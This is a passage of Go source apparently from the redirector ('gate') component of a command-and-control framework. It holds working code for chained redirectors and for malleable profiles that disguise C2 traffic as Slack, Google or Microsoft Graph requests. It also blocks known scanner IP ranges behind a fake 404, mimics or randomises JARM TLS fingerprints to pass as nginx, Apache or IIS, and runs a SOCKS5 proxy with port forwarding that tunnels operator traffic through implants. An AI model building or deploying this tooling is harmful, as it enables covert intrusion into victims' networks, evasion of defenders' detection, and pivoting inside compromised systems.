		hdr[0] = 0x82
		hdr[1] = 127
		binary.BigEndian.PutUint64(hdr[2:], uint64(l))
	}
	conn.Write(hdr)
	_, err := conn.Write(data)
	return err
}

func hasTransport(cfg *gateConfig, t string) bool {
	for _, tr := range cfg.Transports {
		if tr == t {
			return true
		}
	}
	return false
}


// ── Gap 116: Redirector Chaining ──

func chainedHTTPClient(cfg *gateConfig) *http.Client {
	return &http.Client{
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
		Timeout: 60 * time.Second,
	}
}

func chainedBaseURL(cfg *gateConfig) string {
	if cfg.NextHop != "" {
		scheme := "http"
		if cfg.NextHopTLS {
			scheme = "https"
		}
		host := cfg.NextHop
		if !strings.Contains(host, ":") {
			if cfg.NextHopTLS {
				host += ":443"
			} else {
				host += ":80"
			}
		}
		return fmt.Sprintf("%s://%s", scheme, host)
	}
	return saasBaseURL(cfg)
}

func startChainHealthCheck(cfg *gateConfig) {
	if cfg.NextHop == "" {
		return
	}
	go func() {
		client := chainedHTTPClient(cfg)
		base := chainedBaseURL(cfg)
		for {
			time.Sleep(300 * time.Second)
			req, _ := http.NewRequest("GET", base+"/api/gate/health", nil)
			if req == nil {
				continue
			}
			req.Header.Set("X-Gate-Token", cfg.GateToken)
			resp, err := doUp(cfg, client, req)
			if err != nil {
				fmt.Fprintf(os.Stderr, "[gate] chain health: next hop %s unreachable: %v\n", cfg.NextHop, err)
				reportClient := saasHTTPClient(cfg)
				reportBase := saasBaseURL(cfg)
				body, _ := json.Marshal(map[string]string{
					"gate_token": cfg.GateToken,
					"status":     "chain_down",
					"next_hop":   cfg.NextHop,
					"error":      err.Error(),
				})
				pr, _ := http.NewRequest("POST", reportBase+"/api/gate/health/report",
					strings.NewReader(string(body)))
				if pr != nil {
					pr.Header.Set("X-Gate-Token", cfg.GateToken)
					pr.Header.Set("Content-Type", "application/json")
					r, e := doUp(cfg, reportClient, pr)
					if e == nil && r != nil {
						r.Body.Close()
					}
				}
				continue
			}
			resp.Body.Close()
			if resp.StatusCode >= 400 {
				fmt.Fprintf(os.Stderr, "[gate] chain health: next hop %s returned %d\n", cfg.NextHop, resp.StatusCode)
			}
		}
	}()
}

// ── Gap 117: Malleable Traffic Profiles (Gate-Side) ──

type malleableProfile struct {
	Name         string            `json:"name"`
	ContentType  string            `json:"content_type"`
	UserAgent    string            `json:"user_agent"`
	PathPatterns []string          `json:"path_patterns"`
	Headers      map[string]string `json:"headers"`
	WrapKey      string            `json:"wrap_key"`
	BodyPrefix   string            `json:"body_prefix"`
	BodySuffix   string            `json:"body_suffix"`
}

var builtinProfiles = map[string]malleableProfile{
	"slack_webhook": {
		Name:        "slack_webhook",
		ContentType: "application/json",
		UserAgent:   "Slackbot 1.0 (+https://api.slack.com/robots)",
		PathPatterns: []string{
			"/services/T*/B*/",
			"/api/chat.postMessage",
		},
		Headers: map[string]string{
			"X-Slack-Request-Timestamp": "{{timestamp}}",
		},
		WrapKey:    "payload",
		BodyPrefix: `{"text":"`,
		BodySuffix: `"}`,
	},
	"google_api": {
		Name:        "google_api",
		ContentType: "application/json",
		UserAgent:   "google-api-client/1.0",
		PathPatterns: []string{
			"/v1/projects/*/messages:send",
			"/oauth2/v4/token",
		},
		Headers: map[string]string{
			"X-Goog-Api-Key": "{{token}}",
		},
		WrapKey:    "data",
		BodyPrefix: `{"message":{"data":"`,
		BodySuffix: `"}}`,
	},
	"microsoft_graph": {
		Name:        "microsoft_graph",
		ContentType: "application/json",
		UserAgent:   "GraphClient/5.0",
		PathPatterns: []string{
			"/v1.0/me/messages",
			"/v1.0/me/drive/root/children",
		},
		Headers: map[string]string{
			"Authorization": "Bearer {{token}}",
		},
		WrapKey:    "value",
		BodyPrefix: `{"value":"`,
		BodySuffix: `"}`,
	},
}

var activeProfile *malleableProfile

func loadProfile(cfg *gateConfig) {
	if cfg.Profile == "" && cfg.ProfileFile == "" {
		return
	}

	if cfg.ProfileFile != "" {
		data, err := os.ReadFile(cfg.ProfileFile)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[gate] profile file load failed: %v\n", err)
			return
		}
		var p malleableProfile
		if json.Unmarshal(data, &p) == nil {
			activeProfile = &p
			fmt.Printf("[gate] Loaded malleable profile from %s\n", cfg.ProfileFile)
			return
		}
	}

	if p, ok := builtinProfiles[cfg.Profile]; ok {
		activeProfile = &p
		fmt.Printf("[gate] Using built-in profile: %s\n", cfg.Profile)
	}
}

func profileUnwrap(r *http.Request) {
	if activeProfile == nil {
		return
	}
	if r.Header.Get("X-Grevikt-Build") == "" {
		return
	}
	if strings.HasPrefix(r.URL.Path, "/api/") {
		return
	}
	for k := range activeProfile.Headers {
		r.Header.Del(k)
	}
}

// ── Gap 118: Geo/IP Filtering ──

var (
	denyIPs    = make(map[string]bool)
	allowGeo   []string
	denyGeo    []string
	geoBlockPage = "<html><head><title>404</title></head><body><h1>Not Found</h1></body></html>"
)

func loadGeoFilter(cfg *gateConfig) {
	allowGeo = cfg.AllowCountries
	denyGeo = cfg.DenyCountries
	if cfg.BlockPage != "" {
		geoBlockPage = cfg.BlockPage
	}

	if cfg.DenyIPsFile != "" {
		data, err := os.ReadFile(cfg.DenyIPsFile)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[gate] deny IPs file load failed: %v\n", err)
		} else {
			for _, line := range strings.Split(string(data), "\n") {
				line = strings.TrimSpace(line)
				if line == "" || strings.HasPrefix(line, "#") {
					continue
				}
				if strings.Contains(line, "/") {
					_, ipnet, err := net.ParseCIDR(line)
					if err == nil {
						denyIPs[ipnet.String()] = true
					}
				} else {
					denyIPs[line] = true
				}
			}
			fmt.Printf("[gate] Loaded %d deny IP entries\n", len(denyIPs))
		}
	}

	loadScannerRanges()
}

var scannerRanges = []string{
	"71.6.146.0/24", "71.6.147.0/24",
	"80.82.77.0/24", "80.82.78.0/24",
	"93.120.27.0/24",
	"94.102.49.0/24",
	"185.142.236.0/24",
	"198.20.69.0/24", "198.20.70.0/24", "198.20.99.0/24",
	"162.142.125.0/24",
	"167.248.133.0/24",
}

func loadScannerRanges() {
	for _, cidr := range scannerRanges {
		denyIPs[cidr] = true
	}
}

func isIPBlocked(remoteAddr string) bool {
	host, _, err := net.SplitHostPort(remoteAddr)
	if err != nil {
		host = remoteAddr
	}

	if denyIPs[host] {
		return true
	}

	ip := net.ParseIP(host)
	if ip == nil {
		return false
	}

	for cidr := range denyIPs {
		if strings.Contains(cidr, "/") {
			_, ipnet, err := net.ParseCIDR(cidr)
			if err == nil && ipnet.Contains(ip) {
				return true
			}
		}
	}

	return false
}

// ── Gap 119: JARM Fingerprint Randomization ──

type jarmProfile struct {
	CipherSuites    []uint16
	MinVersion      uint16
	MaxVersion      uint16
	CurvePrefs      []tls.CurveID
}

var jarmProfiles = map[string]jarmProfile{
	"mimic_nginx": {
		CipherSuites: []uint16{
			tls.TLS_AES_128_GCM_SHA256,
			tls.TLS_AES_256_GCM_SHA384,
			tls.TLS_CHACHA20_POLY1305_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
			tls.TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256,
		},
		MinVersion: tls.VersionTLS12,
		MaxVersion: tls.VersionTLS13,
		CurvePrefs: []tls.CurveID{tls.X25519, tls.CurveP256, tls.CurveP384},
	},
	"mimic_apache": {
		CipherSuites: []uint16{
			tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
			tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
			tls.TLS_AES_256_GCM_SHA384,
			tls.TLS_AES_128_GCM_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA,
			tls.TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA,
		},
		MinVersion: tls.VersionTLS12,
		MaxVersion: tls.VersionTLS13,
		CurvePrefs: []tls.CurveID{tls.CurveP256, tls.CurveP384, tls.X25519},
	},
	"mimic_iis": {
		CipherSuites: []uint16{
			tls.TLS_AES_256_GCM_SHA384,
			tls.TLS_AES_128_GCM_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
			tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
			tls.TLS_RSA_WITH_AES_256_GCM_SHA384,
			tls.TLS_RSA_WITH_AES_128_GCM_SHA256,
		},
		MinVersion: tls.VersionTLS12,
		MaxVersion: tls.VersionTLS13,
		CurvePrefs: []tls.CurveID{tls.CurveP256, tls.CurveP384},
	},
}

func applyJARM(tlsCfg *tls.Config, cfg *gateConfig) {
	mode := cfg.JarmMode
	if mode == "" {
		return
	}

	if profile, ok := jarmProfiles[mode]; ok {
		tlsCfg.CipherSuites = profile.CipherSuites
		tlsCfg.MinVersion = profile.MinVersion
		tlsCfg.MaxVersion = profile.MaxVersion
		tlsCfg.CurvePreferences = profile.CurvePrefs
		fmt.Printf("[gate] JARM: mimicking %s\n", mode)
		return
	}

	if mode == "random" {
		seed := cfg.JarmSeed
		if seed == "" {
			b := make([]byte, 16)
			rand.Read(b)
			seed = hex.EncodeToString(b)
			cfg.JarmSeed = seed
		}

		allCiphers := []uint16{
			tls.TLS_AES_128_GCM_SHA256,
			tls.TLS_AES_256_GCM_SHA384,
			tls.TLS_CHACHA20_POLY1305_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
			tls.TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA,
			tls.TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA,
			tls.TLS_RSA_WITH_AES_128_GCM_SHA256,
			tls.TLS_RSA_WITH_AES_256_GCM_SHA384,
		}

		seedBytes, _ := hex.DecodeString(seed)
		if len(seedBytes) < 4 {
			seedBytes = []byte{0x42, 0x13, 0x37, 0x00}
		}
		seedVal := int(binary.BigEndian.Uint32(seedBytes[:4]))

		shuffled := make([]uint16, len(allCiphers))
		copy(shuffled, allCiphers)
		for i := len(shuffled) - 1; i > 0; i-- {
			j := ((seedVal * (i + 1)) % (i + 1))
			if j < 0 {
				j = -j
			}
			shuffled[i], shuffled[j] = shuffled[j], shuffled[i]
		}

		count := 4 + (seedVal % 4)
		if count > len(shuffled) {
			count = len(shuffled)
		}
		tlsCfg.CipherSuites = shuffled[:count]

		allCurves := []tls.CurveID{tls.X25519, tls.CurveP256, tls.CurveP384}
		curveShuffle := make([]tls.CurveID, len(allCurves))
		copy(curveShuffle, allCurves)
		for i := len(curveShuffle) - 1; i > 0; i-- {
			j := ((seedVal * (i + 2)) % (i + 1))
			if j < 0 {
				j = -j
			}
			curveShuffle[i], curveShuffle[j] = curveShuffle[j], curveShuffle[i]
		}
		tlsCfg.CurvePreferences = curveShuffle
		tlsCfg.MinVersion = tls.VersionTLS12
		tlsCfg.MaxVersion = tls.VersionTLS13

		fmt.Printf("[gate] JARM: random fingerprint (seed: %s)\n", seed[:8])
	}
}

// ── Malleable Profile Rewrite ──

func malleableRewrite(r *http.Request) {
	if r.Header.Get("X-Grevikt-Build") == "" {
		return
	}
	if strings.HasPrefix(r.URL.Path, "/api/") {
		return
	}
	tag := r.Header.Get("X-Tag")
	if tag != "" {
		r.URL.Path = "/api/report"
		r.URL.RawQuery = ""
		return
	}
	sid := r.URL.Query().Get("s")
	if sid != "" {
		r.URL.Path = "/api/config/" + sid
		r.URL.RawQuery = ""
	}
}

// ── SOCKS5 Proxy ──

type socksSession struct {
	sessionID string
	listener  net.Listener
	port      int
	conns     map[int]net.Conn
	nextCID   int
	mu        sync.Mutex
	done      chan struct{}
	connCount int64
}

// ── Port Forwarding ──

type portfwdEntry struct {
	fwdID    int
	lport    int
	listener net.Listener
	pending  chan net.Conn // operator connections waiting for implant accept
	done     chan struct{}
}

var (
	portfwdSessions = make(map[string]map[int]*portfwdEntry) // sessionID → fwdID → entry
	portfwdMu       sync.Mutex
)

func portfwdStart(sessionID string, fwdID, lport int, cfg *gateConfig) (int, error) {
	portfwdMu.Lock()
	defer portfwdMu.Unlock()

	if portfwdSessions[sessionID] == nil {
		portfwdSessions[sessionID] = make(map[int]*portfwdEntry)
	}
	if pfe, ok := portfwdSessions[sessionID][fwdID]; ok {
		return pfe.lport, nil // already listening
	}

	addr := fmt.Sprintf("127.0.0.1:%d", lport)
	if lport == 0 {
		addr = "127.0.0.1:0"
	}
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return 0, err
	}
	actualPort := ln.Addr().(*net.TCPAddr).Port

	pfe := &portfwdEntry{
		fwdID:    fwdID,
		lport:    actualPort,
		listener: ln,
		pending:  make(chan net.Conn, 32),
		done:     make(chan struct{}),
	}
	portfwdSessions[sessionID][fwdID] = pfe

	go portfwdAcceptLoop(pfe)

	// tell implant to bind lport on the remote end
	socksSendCmd(sessionID, fmt.Sprintf("portfwd:add:%d:%d", fwdID, lport), cfg)

	fmt.Printf("[gate] portfwd %d for %s on 127.0.0.1:%d\n", fwdID, sessionID, actualPort)
	return actualPort, nil
}

func portfwdStop(sessionID string, fwdID int, cfg *gateConfig) {
	portfwdMu.Lock()
	m := portfwdSessions[sessionID]
	var pfe *portfwdEntry
	if m != nil {
		pfe = m[fwdID]
		if pfe != nil {
			delete(m, fwdID)
		}
	}
	portfwdMu.Unlock()

	if pfe == nil {
		return
	}
	close(pfe.done)
	pfe.listener.Close()
	// drain pending operator connections
	for {
		select {
		case c := <-pfe.pending:
			c.Close()
		default:
			goto drained
		}
	}
drained:
	socksSendCmd(sessionID, fmt.Sprintf("portfwd:del:%d", fwdID), cfg)
}

func portfwdStopAll(sessionID string) {
	portfwdMu.Lock()
	m := portfwdSessions[sessionID]
	delete(portfwdSessions, sessionID)
	portfwdMu.Unlock()

	if m == nil {
		return
	}
	for _, pfe := range m {
		close(pfe.done)
		pfe.listener.Close()
	}
}

func portfwdAcceptLoop(pfe *portfwdEntry) {
	for {
		conn, err := pfe.listener.Accept()
		if err != nil {
			select {
			case <-pfe.done:
				return
			default:
				time.Sleep(50 * time.Millisecond)
				continue
			}
		}
		select {
		case pfe.pending <- conn:
		default:
			conn.Close() // pending queue full
		}
	}
}

func portfwdHandleConn(sl *socksSession, sessionID string, fwdID, connID int, cfg *gateConfig) {
	portfwdMu.Lock()
	m := portfwdSessions[sessionID]
	var pfe *portfwdEntry
	if m != nil {
		pfe = m[fwdID]
	}
	portfwdMu.Unlock()

	if pfe == nil {
		socksSendCmd(sessionID, fmt.Sprintf("socks:close:%d", connID), cfg)
		return
	}

	// wait up to 15s for an operator connection on the local listener
	var opConn net.Conn
	select {
	case opConn = <-pfe.pending:
	case <-time.After(15 * time.Second):
		socksSendCmd(sessionID, fmt.Sprintf("socks:close:%d", connID), cfg)
		return
	case <-pfe.done:
		socksSendCmd(sessionID, fmt.Sprintf("socks:close:%d", connID), cfg)
		return
	}

	// register operator conn in sl.conns so SOCKS_DATA/SOCKS_CLOSE handling works
	atomic.AddInt64(&sl.connCount, 1)
	sl.mu.Lock()
	sl.conns[connID] = opConn
	sl.mu.Unlock()

	// relay: operator → implant
	go func() {
		defer func() {
			atomic.AddInt64(&sl.connCount, -1)
			socksSendCmd(sessionID, fmt.Sprintf("socks:close:%d", connID), cfg)
			sl.mu.Lock()
			if c, ok := sl.conns[connID]; ok {
				c.Close()
				delete(sl.conns, connID)
			}
			sl.mu.Unlock()
		}()
		buf := make([]byte, 8192)
		for {
			select {
			case <-sl.done:
				return
			default:
			}
			opConn.SetReadDeadline(time.Now().Add(500 * time.Millisecond))
			n, err := opConn.Read(buf)
			if n > 0 {
				b64 := base64.StdEncoding.EncodeToString(buf[:n])
				socksSendCmd(sessionID, fmt.Sprintf("socks:data:%d:%s", connID, b64), cfg)
			}
			if err != nil {
				if netErr, ok := err.(net.Error); ok && netErr.Timeout() {
					continue
				}
				return
			}
		}
	}()
}

var (
	socksListeners = make(map[string]*socksSession)
	socksMu        sync.Mutex
)

func socksStart(sessionID string, cfg *gateConfig) (int, error) {
	socksMu.Lock()
	defer socksMu.Unlock()

	if sl, ok := socksListeners[sessionID]; ok {
		return sl.port, nil
	}

	ln, err := net.Listen("tcp", ":0")
	if err != nil {
		return 0, err
	}
	port := ln.Addr().(*net.TCPAddr).Port

	sl := &socksSession{
		sessionID: sessionID,
		listener:  ln,
		port:      port,
		conns:     make(map[int]net.Conn),
		nextCID:   1,
		done:      make(chan struct{}),
	}
	socksListeners[sessionID] = sl

	go socksAcceptLoop(sl, cfg)
	go socksRecvLoop(sl, cfg)

	fmt.Printf("[gate] SOCKS5 proxy for %s on :%d\n", sessionID, port)
	return port, nil
}

func socksStop(sessionID string) {
	socksMu.Lock()
	sl, ok := socksListeners[sessionID]
	if ok {
		delete(socksListeners, sessionID)
	}
	socksMu.Unlock()

	if !ok {
		return
	}

	close(sl.done)
	sl.listener.Close()

	sl.mu.Lock()
	for cid, conn := range sl.conns {
		conn.Close()
		delete(sl.conns, cid)
	}
	sl.mu.Unlock()

	portfwdStopAll(sessionID)
	fmt.Printf("[gate] SOCKS5 proxy stopped for %s\n", sessionID)
}

func socksAcceptLoop(sl *socksSession, cfg *gateConfig) {
	for {
		conn, err := sl.listener.Accept()
		if err != nil {
			select {
			case <-sl.done:
				return
			default:
				continue
			}
		}
		go socksHandleClient(sl, conn, cfg)
	}
}

func socksHandleClient(sl *socksSession, conn net.Conn, cfg *gateConfig) {
	defer conn.Close()
	atomic.AddInt64(&sl.connCount, 1)
	defer atomic.AddInt64(&sl.connCount, -1)

	conn.SetDeadline(time.Now().Add(10 * time.Second))

	// SOCKS5 auth negotiation
	buf := make([]byte, 2)
	if _, err := io.ReadFull(conn, buf); err != nil {
		return
	}
	if buf[0] != 0x05 {
		return
	}
	methods := make([]byte, buf[1])
	if _, err := io.ReadFull(conn, methods); err != nil {
		return
	}
	// No auth
	conn.Write([]byte{0x05, 0x00})

	// SOCKS5 connect request
	req := make([]byte, 4)
	if _, err := io.ReadFull(conn, req); err != nil {
		return
	}
	if req[1] != 0x01 { // only CONNECT
		conn.Write([]byte{0x05, 0x07, 0x00, 0x01, 0, 0, 0, 0, 0, 0})
		return
	}

	var dstHost string
	atyp := req[3]
	switch atyp {
	case 0x01: // IPv4
		ipBuf := make([]byte, 4)
		if _, err := io.ReadFull(conn, ipBuf); err != nil {
			return
		}
		dstHost = net.IP(ipBuf).String()
	case 0x03: // Domain
		dlenBuf := make([]byte, 1)
		if _, err := io.ReadFull(conn, dlenBuf); err != nil {
			return
		}
		domBuf := make([]byte, dlenBuf[0])
		if _, err := io.ReadFull(conn, domBuf); err != nil {
			return
		}
		dstHost = string(domBuf)
	case 0x04: // IPv6
		ipBuf := make([]byte, 16)
		if _, err := io.ReadFull(conn, ipBuf); err != nil {
			return
		}
		dstHost = net.IP(ipBuf).String()
	default:
		conn.Write([]byte{0x05, 0x08, 0x00, 0x01, 0, 0, 0, 0, 0, 0})
		return
	}

	portBuf := make([]byte, 2)
	if _, err := io.ReadFull(conn, portBuf); err != nil {
		return
	}
	dstPort := binary.BigEndian.Uint16(portBuf)

	// Assign connection ID
	sl.mu.Lock()
	cid := sl.nextCID
	sl.nextCID++
	sl.conns[cid] = conn
	sl.mu.Unlock()

	conn.SetDeadline(time.Time{}) // clear deadline for relay phase

	// Send open command to implant via SaaS
	cmd := fmt.Sprintf("socks:open:%d:%s:%d", cid, dstHost, dstPort)
	socksSendCmd(sl.sessionID, cmd, cfg)

	// Wait for SOCKS_OK or SOCKS_FAIL (poll via a channel is complex, so we use a simple flag approach)
	// The recv loop sets connect results
	resultCh := socksRegisterConnect(sl, cid)
	timer := time.NewTimer(30 * time.Second)
	defer timer.Stop()

	var success bool
	select {
	case success = <-resultCh:
	case <-timer.C:
		success = false
	case <-sl.done:
		return
	}

	if !success {
		conn.Write([]byte{0x05, 0x05, 0x00, 0x01, 0, 0, 0, 0, 0, 0})
		sl.mu.Lock()
		delete(sl.conns, cid)
		sl.mu.Unlock()
		return
	}

	// Connection established
	conn.Write([]byte{0x05, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0})

	// Relay: read from operator, send to implant
	buf = make([]byte, 8192)
	for {
		select {
		case <-sl.done:
			return
		default:
		}
		conn.SetReadDeadline(time.Now().Add(500 * time.Millisecond))
		n, err := conn.Read(buf)
		if n > 0 {
			b64 := base64.StdEncoding.EncodeToString(buf[:n])
			socksSendCmd(sl.sessionID, fmt.Sprintf("socks:data:%d:%s", cid, b64), cfg)
		}
		if err != nil {
			if netErr, ok := err.(net.Error); ok && netErr.Timeout() {
				continue
			}
			socksSendCmd(sl.sessionID, fmt.Sprintf("socks:close:%d", cid), cfg)
			sl.mu.Lock()
			delete(sl.conns, cid)
			sl.mu.Unlock()
			return
		}
	}
}

// Connect result tracking
var (
	connectResults   = make(map[string]map[int]chan bool) // sessionID -> cid -> result
	connectResultsMu sync.Mutex
)

func socksRegisterConnect(sl *socksSession, cid int) <-chan bool {
	connectResultsMu.Lock()
	defer connectResultsMu.Unlock()
	if connectResults[sl.sessionID] == nil {
		connectResults[sl.sessionID] = make(map[int]chan bool)
	}
	ch := make(chan bool, 1)
	connectResults[sl.sessionID][cid] = ch
	return ch
}

func socksDeliverConnect(sessionID string, cid int, ok bool) {
	connectResultsMu.Lock()
	defer connectResultsMu.Unlock()
	m := connectResults[sessionID]
	if m == nil {
		return
	}
	ch, exists := m[cid]
	if exists {
		ch <- ok
		delete(m, cid)
	}
}

func socksSendCmd(sessionID, cmd string, cfg *gateConfig) {
	client := saasHTTPClient(cfg)
	base := saasBaseURL(cfg)

	bodyJSON, _ := json.Marshal(map[string]string{
		"session_id": sessionID,
		"cmd":        cmd,
	})
	req, _ := http.NewRequest("POST", base+"/api/gate/socks/cmd",
		bytes.NewReader(bodyJSON))
	if req == nil {
		return
	}
	req.Header.Set("X-Gate-Token", cfg.GateToken)
	req.Header.Set("Content-Type", "application/json")

	resp, err := doUp(cfg, client, req)
	if err != nil {
		return
	}
	resp.Body.Close()
}

func socksRecvLoop(sl *socksSession, cfg *gateConfig) {
	base := saasBaseURL(cfg)
	recvClient := &http.Client{
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
		Timeout: 35 * time.Second,
	}

	for {
		select {
		case <-sl.done:
			return
		default:
		}

		req, _ := http.NewRequest("GET",
			base+"/api/gate/socks/recv/"+sl.sessionID, nil)
		if req == nil {
			time.Sleep(time.Second)
			continue
		}
		req.Header.Set("X-Gate-Token", cfg.GateToken)

		resp, err := doUp(cfg, recvClient, req)
		if err != nil {
			select {
			case <-sl.done:
				return
			default:
				time.Sleep(time.Second)
				continue
			}
		}

		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()

		var result struct {
			Messages []string `json:"messages"`
		}
		if json.Unmarshal(body, &result) != nil {
			continue
		}

		for _, msg := range result.Messages {
			socksProcessMsg(sl, msg, cfg)
		}
	}
}

func socksProcessMsg(sl *socksSession, msg string, cfg *gateConfig) {
	if strings.HasPrefix(msg, "SOCKS_OK:") {
		cid, _ := strconv.Atoi(msg[9:])
		socksDeliverConnect(sl.sessionID, cid, true)
	} else if strings.HasPrefix(msg, "SOCKS_FAIL:") {
		cid, _ := strconv.Atoi(msg[11:])
		socksDeliverConnect(sl.sessionID, cid, false)
	} else if strings.HasPrefix(msg, "SOCKS_DATA:") {
		parts := strings.SplitN(msg, ":", 3)
		if len(parts) == 3 {
			cid, _ := strconv.Atoi(parts[1])
			data, err := base64.StdEncoding.DecodeString(parts[2])
			if err != nil {
				return
			}
			sl.mu.Lock()
			conn, ok := sl.conns[cid]
			sl.mu.Unlock()
			if ok {
				conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
				conn.Write(data)
			}
		}
	} else if strings.HasPrefix(msg, "SOCKS_CLOSE:") {
		cid, _ := strconv.Atoi(msg[12:])
		sl.mu.Lock()
		conn, ok := sl.conns[cid]
		if ok {
			conn.Close()
			delete(sl.conns, cid)
		}
		sl.mu.Unlock()
	} else if strings.HasPrefix(msg, "SOCKS_FWD_CONN:") {
		// implant accepted a new connection on a port-forward listener
		parts := strings.SplitN(msg[15:], ":", 2)
		if len(parts) == 2 {
			fwdID, _ := strconv.Atoi(parts[0])
			connID, _ := strconv.Atoi(parts[1])
			go portfwdHandleConn(sl, sl.sessionID, fwdID, connID, cfg)
		}
	}
}

func socksHandleAPI(w http.ResponseWriter, r *http.Request, cfg *gateConfig) {
	// Intercept /api/sessions/{sid}/socks/{action}
	// Path: /api/sessions/SESSION_ID/socks/start|stop|status
	parts := strings.Split(r.URL.Path, "/")
	// parts: ["", "api", "sessions", SID, "socks", ACTION]
	if len(parts) < 6 {
		http.Error(w, "bad path", 400)
		return
	}
	sessionID := parts[3]
	action := parts[5]

	client := saasHTTPClient(cfg)
	base := saasBaseURL(cfg)

	switch action {
	case "start":
		// Forward to SaaS for auth validation
		fwdReq, _ := http.NewRequest(r.Method, base+r.URL.Path, r.Body)
		if fwdReq == nil {
			http.Error(w, "internal error", 500)
			return
		}
		for k, v := range r.Header {
			fwdReq.Header[k] = v
		}
		fwdReq.Header.Set("X-Gate-Token", cfg.GateToken)

		resp, err := doUp(cfg, client, fwdReq)
		if err != nil {
			http.Error(w, "upstream error", 502)
			return
		}
		respBody, _ := io.ReadAll(resp.Body)
		resp.Body.Close()

		if resp.StatusCode != 200 {
			w.WriteHeader(resp.StatusCode)
			w.Write(respBody)
			return
		}

		port, err := socksStart(sessionID, cfg)
		if err != nil {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(500)
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}

		// Report port back to SaaS
		bodyJSON, _ := json.Marshal(map[string]interface{}{
			"session_id": sessionID,
			"port":       port,
		})
		pr, _ := http.NewRequest("POST", base+"/api/gate/socks/started",
			bytes.NewReader(bodyJSON))
		if pr != nil {
			pr.Header.Set("X-Gate-Token", cfg.GateToken)
			pr.Header.Set("Content-Type", "application/json")
			r2, err2 := doUp(cfg, client, pr)
			if err2 == nil {
				r2.Body.Close()
			}
		}

		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]interface{}{
			"ok":   true,
			"port": port,
		})

	case "stop":
		fwdReq, _ := http.NewRequest(r.Method, base+r.URL.Path, r.Body)
		if fwdReq == nil {
			http.Error(w, "internal error", 500)
			return
		}
		for k, v := range r.Header {
			fwdReq.Header[k] = v
		}
		fwdReq.Header.Set("X-Gate-Token", cfg.GateToken)

		resp, err := doUp(cfg, client, fwdReq)
		if err != nil {
			http.Error(w, "upstream error", 502)
			return
		}
		respBody, _ := io.ReadAll(resp.Body)
		resp.Body.Close()

		if resp.StatusCode != 200 {
			w.WriteHeader(resp.StatusCode)
			w.Write(respBody)
			return
		}

		socksStop(sessionID)

		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]interface{}{"ok": true})

	case "status":
		socksMu.Lock()
		sl, ok := socksListeners[sessionID]
		socksMu.Unlock()

		active := false
		port := 0
		conns := int64(0)
		if ok {
			active = true
			port = sl.port
			conns = atomic.LoadInt64(&sl.connCount)
		}

		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]interface{}{
			"active":      active,
			"port":        port,
			"connections": conns,
		})

	case "portfwd_add":
		var body struct {
			FwdID int `json:"fwd_id"`
			LPort int `json:"lport"`
		}
		if json.NewDecoder(r.Body).Decode(&body) != nil || body.FwdID <= 0 || body.LPort <= 0 {
			http.Error(w, "bad request", 400)
			return
		}
		socksMu.Lock()
		sl := socksListeners[sessionID]
		socksMu.Unlock()
		if sl == nil {
			http.Error(w, "socks not started for session", 400)
			return
		}
		actualPort, err := portfwdStart(sessionID, body.FwdID, body.LPort, cfg)
		if err != nil {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(500)
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]interface{}{
			"ok":    true,
			"fwd_id": body.FwdID,
			"port":  actualPort,
		})

	case "portfwd_del":
		var body struct {
			FwdID int `json:"fwd_id"`
		}
		if json.NewDecoder(r.Body).Decode(&body) != nil || body.FwdID <= 0 {
			http.Error(w, "bad request", 400)
			return
		}
		portfwdStop(sessionID, body.FwdID, cfg)
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]interface{}{"ok": true})

	case "portfwd_list":
		portfwdMu.Lock()
		m := portfwdSessions[sessionID]
		type pfwdInfo struct {
			FwdID int `json:"fwd_id"`
			LPort int `json:"lport"`
		}
		var list []pfwdInfo
		for _, pfe := range m {
			list = append(list, pfwdInfo{FwdID: pfe.fwdID, LPort: pfe.lport})
		}
		portfwdMu.Unlock()
		if list == nil {
			list = []pfwdInfo{}
		}
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]interface{}{"forwards": list})

	default:
		http.Error(w, "unknown action", 400)
	}
}


func gateDir() string {
	home, _ := os.UserHomeDir()
	return filepath.Join(home, ".gate")
}

func configPath() string {
	return filepath.Join(gateDir(), "config.json")
}

func loadConfigFile() (*gateConfig, error) {
	data, err := os.ReadFile(configPath())
	if err != nil {
		return nil, err
	}
	var cfg gateConfig
	if err := json.Unmarshal(data, &cfg); err != nil {
		return nil, err
	}
	return &cfg, nil
}

func saveConfigFile(cfg *gateConfig) error {
	dir := gateDir()
	os.MkdirAll(dir, 0700)
	data, _ := json.MarshalIndent(cfg, "", "  ")
	return os.WriteFile(configPath(), data, 0600)
}

func installService() {
